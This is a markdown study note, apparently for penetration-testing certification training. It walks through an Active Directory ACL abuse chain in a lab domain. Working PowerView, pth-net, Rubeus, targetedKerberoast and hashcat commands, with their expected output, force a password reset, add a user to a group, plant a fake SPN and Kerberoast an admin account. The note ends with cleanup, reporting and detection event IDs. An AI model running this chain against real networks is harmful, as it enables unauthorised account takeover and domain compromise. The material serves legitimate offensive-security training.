---
tags:
  - cpts
  - active-directory
  - acl-abuse
  - kerberoasting
  - powerview
  - post-exploitation
date: "2026-08-14"
status: complete
difficulty: high
---

# 🎯 ACL Abuse Tactics

> [!ABSTRACT] Objective
> Execute a complete **multi-step attack chain** from initial user compromise to domain-level privilege escalation, utilizing misconfigured ACL permissions discovered during enumeration in Active Directory environments.

> [!INFO] Overview
> ACL Abuse Tactics represents the **practical exploitation phase** of Access Control List attacks. This module demonstrates how to chain misconfigured permissions (like `GenericWrite`, `GenericAll`, and `User-Force-Change-Password`) to pivot across accounts and ultimately achieve DCSync capabilities.

---

## 🔗 Attack Chain Overview

> [!ATTENTION] Complete Attack Path (Mental Model)
> ```text
> wley (compromised) 
>  └─[User-Force-Change-Password]─> damundsen (password change) 
>      └─[GenericWrite]─> Help Desk Level 1 (group membership) 
>          └─[Nested Groups]─> Information Technology 
>              └─[GenericAll]─> adunn (Target Control) 
>                  └─[Targeted Kerberoasting]─> DCSync capabilities
> ```
> 
> **Attack Flow:**
> 1. **Initial Access**: `wley` user (hash cracked from Responder).
> 2. **Password Change**: Force change `damundsen` password.
> 3. **Group Membership**: Add `damundsen` to "Help Desk Level 1" group.
> 4. **Nested Privileges**: Inherit "Information Technology" group membership.
> 5. **Target Control**: Leverage `GenericAll` over `adunn` user.
> 6. **Final Goal**: DCSync attack for domain compromise.

---

## 🚀 Step 1: Authentication Setup

### Creating PSCredential Objects

> [!EXAMPLE] Initial wley Authentication
> ```powershell
> # Create secure password object for wley user
> $SecPassword = ConvertTo-SecureString '<PASSWORD HERE>' -AsPlainText -Force
> 
> # Create credential object for wley
> $Cred = New-Object System.Management.Automation.PSCredential('INLANEFREIGHT\wley', $SecPassword)
> ```

> [!EXAMPLE] Target Password Preparation
> ```powershell
> # Create secure password for target user damundsen
> $damundsenPassword = ConvertTo-SecureString 'Pwn3d_by_ACLs!' -AsPlainText -Force
> ```

> [!WARNING] Key Security Considerations (OPSEC)
> - **PowerShell Logging**: Commands will be logged in PowerShell transcripts (Event ID 4104).
> - **Memory Exposure**: `SecureString` objects may be retrievable from memory.
> - **Process Monitoring**: Authentication attempts generate security events.
> - **Network Traffic**: LDAP modifications are observable on the wire.

---

## 🔐 Step 2: Password Manipulation Attack

### Leveraging User-Force-Change-Password Rights

> [!EXAMPLE] PowerView Password Change
> ```powershell
> # Navigate to tools directory
> cd C:\Tools\
> 
> # Import PowerView module
> Import-Module .\PowerView.ps1
> 
> # Force password change for damundsen user
> Set-DomainUserPassword -Identity damundsen -AccountPassword $damundsenPassword -Credential $Cred -Verbose
> ```

> [!QUOTE] Expected Output
> ```powershell
> VERBOSE: [Get-PrincipalContext] Using alternate credentials
> VERBOSE: [Set-DomainUserPassword] Attempting to set the password for user 'damundsen'
> VERBOSE: [Set-DomainUserPassword] Password for user 'damundsen' successfully reset
> ```

> [!EXAMPLE] Alternative Linux Approach
> ```bash
> # Using pth-toolkit from Linux attack host
> pth-net rpc password "damundsen" "Pwn3d_by_ACLs!" -U "INLANEFREIGHT/wley%PASSWORD" -S domain_controller_ip
> ```

> [!CHECK] Attack Validation
> ```powershell
> # Test new credentials
> $TestCred = New-Object System.Management.Automation.PSCredential('INLANEFREIGHT\damundsen', $damundsenPassword)
> Get-DomainUser -Identity damundsen -Credential $TestCred
> ```

---

## 👥 Step 3: Group Membership Manipulation

### Preparing damundsen Credentials & Enumeration

> [!EXAMPLE] Preparing Credentials
> ```powershell
> # Create credential object for newly compromised damundsen account
> $SecPassword = ConvertTo-SecureString 'Pwn3d_by_ACLs!' -AsPlainText -Force
> $Cred2 = New-Object System.Management.Automation.PSCredential('INLANEFREIGHT\damundsen', $SecPassword)
> ```

> [!EXAMPLE] Pre-Attack Group Enumeration
> ```powershell
> Get-ADGroup -Identity "Help Desk Level 1" -Properties * | Select -ExpandProperty Members
> ```

> [!QUOTE] Sample Output (Current "Help Desk Level 1" Members)
> ```powershell
> CN=Stella Blagg,OU=Operations,OU=Logistics-LAX...
> CN=Marie Wright,OU=Operations,OU=Logistics-LAX...
> CN=Jerrell Metzler,OU=Operations,OU=Logistics-LAX...
> CN=Evelyn Mailloux,OU=Operations,OU=Logistics-HK...
> # ... <SNIP> ...
> CN=Dagmar Payne,OU=HelpDesk,OU=IT,OU=HQ-NYC,OU=Employees,OU=Corp,DC=INLANEFREIGHT,DC=LOCAL
> ```

### Group Membership Addition Attack

> [!EXAMPLE] Adding User to Group
> ```powershell
> # Add damundsen to Help Desk Level 1 group using GenericWrite rights
> Add-DomainGroupMember -Identity 'Help Desk Level 1' -Members 'damundsen' -Credential $Cred2 -Verbose
> ```

> [!QUOTE] Expected Output
> ```powershell
> VERBOSE: [Get-PrincipalContext] Using alternate credentials
> VERBOSE: [Add-DomainGroupMember] Adding member 'damundsen' to group 'Help Desk Level 1'
> ```

> [!CHECK] Attack Validation
> ```powershell
> # Confirm successful group membership addition
> Get-DomainGroupMember -Identity "Help Desk Level 1" | Select MemberName
> ```
> *Look for `damundsen` in the returned list.*

> [!EXAMPLE] Alternative Linux Approach
> ```bash
> # Using pth-toolkit for group membership modification
> pth-net rpc group addmem "Help Desk Level 1" "damundsen" -U "INLANEFREIGHT/damundsen%Pwn3d_by_ACLs!" -S domain_controller_ip
> ```

---

## 🎯 Step 4: Targeted Kerberoasting Attack

> [!ATTENTION] Rationale: Why Fake SPN?
> - `adunn` is an admin account that **cannot be interrupted** (changing password directly might break services).
> - **GenericAll rights** allow SPN manipulation.
> - **Kerberoasting** provides offline password cracking.
> - More **stealthy** and safer than direct password changes on critical accounts.

### Creating Fake SPN for adunn

> [!EXAMPLE] SPN Creation
> ```powershell
> # Create fake SPN on adunn account using GenericAll rights
> Set-DomainObject -Credential $Cred2 -Identity adunn -SET @{serviceprincipalname='notahacker/LEGIT'} -Verbose
> ```

> [!QUOTE] Expected Output
> ```powershell
> VERBOSE: [Get-Domain] Using alternate credentials for Get-Domain
> VERBOSE: [Get-Domain] Extracted domain 'INLANEFREIGHT' from -Credential
> VERBOSE: [Get-DomainSearcher] search base: LDAP://ACADEMY-EA-DC01.INLANEFREIGHT.LOCAL/DC=INLANEFREIGHT,DC=LOCAL
> VERBOSE: [Set-DomainObject] Setting 'serviceprincipalname' to 'notahacker/LEGIT' for object 'adunn'
> ```

### Kerberoasting Execution

> [!EXAMPLE] Using Rubeus
> ```powershell
> .\Rubeus.exe kerberoast /user:adunn /nowrap
> ```

> [!QUOTE] Expected Rubeus Output
> ```text
> [*] Action: Kerberoasting
> [*] Target User            : adunn
> [*] Target Domain          : INLANEFREIGHT.LOCAL
> [*] Total kerberoastable users : 1
> [*] SamAccountName         : adunn
> [*] ServicePrincipalName   : notahacker/LEGIT
> [*] Supported ETypes       : RC4_HMAC_DEFAULT
> [*] Hash                   : $krb5tgs$23$*adunn$INLANEFREIGHT.LOCAL$notahacker/LEGIT@INLANEFREIGHT.LOCAL*$ <SNIP>
> ```

> [!EXAMPLE] Alternative Linux Approach (targetedKerberoast)
> ```bash
> # Automated SPN management and roasting
> python3 targetedKerberoast.py -d inlanefreight.local -u damundsen -p 'Pwn3d_by_ACLs!' --dc-ip 172.16.5.5 -t adunn
> ```

> [!EXAMPLE] Hash Cracking with Hashcat
> ```bash
> # Extract hash to file
> echo '$krb5tgs$23$*adunn$INLANEFREIGHT.LOCAL$notahacker/LEGIT@INLANEFREIGHT.LOCAL*$[HASH_DATA]' > adunn_tgs.txt
> 
> # Crack with Hashcat (Mode 13100 = Kerberos 5 TGS-REP etype 23)
> hashcat -m 13100 -w 3 -O adunn_tgs.txt /usr/share/wordlists/rockyou.txt
> 
> # Alternative with rules
> hashcat -m 13100 -w 3 -O adunn_tgs.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule
> ```

---

## 🧹 Step 5: Cleanup Procedures

> [!DANGER] CRITICAL: Cleanup Order Matters!
> **Remove the SPN *BEFORE* removing group membership.** If you remove the group membership first, you will lose the `GenericAll` privileges required to clear the SPN, leaving forensic evidence behind!

> [!EXAMPLE] 1. Remove Fake SPN
> ```powershell
> Set-DomainObject -Credential $Cred2 -Identity adunn -Clear serviceprincipalname -Verbose
> ```

> [!EXAMPLE] 2. Remove Group Membership
> ```powershell
> Remove-DomainGroupMember -Identity "Help Desk Level 1" -Members 'damundsen' -Credential $Cred2 -Verbose
> ```

> [!CHECK] 3. Verify Removal
> ```powershell
> # Should return no results
> Get-DomainGroupMember -Identity "Help Desk Level 1" | Select MemberName | ? {$_.MemberName -eq 'damundsen'} -Verbose
> ```

> [!ATTENTION] 4. Password Reset Considerations
> Resetting the password back requires knowledge of the original password or client coordination. 
> **Options:**
> 1. Reset to known/original password if available.
> 2. Coordinate with client for password reset.
> 3. Document change for client to handle.

> [!CHECK] Assessment Documentation Requirements
> **Critical Documentation:**
> - All password changes made during assessment.
> - Group membership modifications.
> - SPN additions/removals.
> - Timestamps of all modifications & Affected user accounts.
> 
> **Client Notification:**
> Include *every* modification in the final report, provide evidence of cleanup, and recommend client verification.

---

## 🚨 Detection and Remediation

### Event Monitoring

> [!INFO] Key Event IDs
> - **Event ID 5136**: Directory Service Object Modified (Detects ACL/attribute changes on DCs).
> - **Event ID 4728**: Member Added to Security-Enabled Global Group (Detects privileged group additions).
>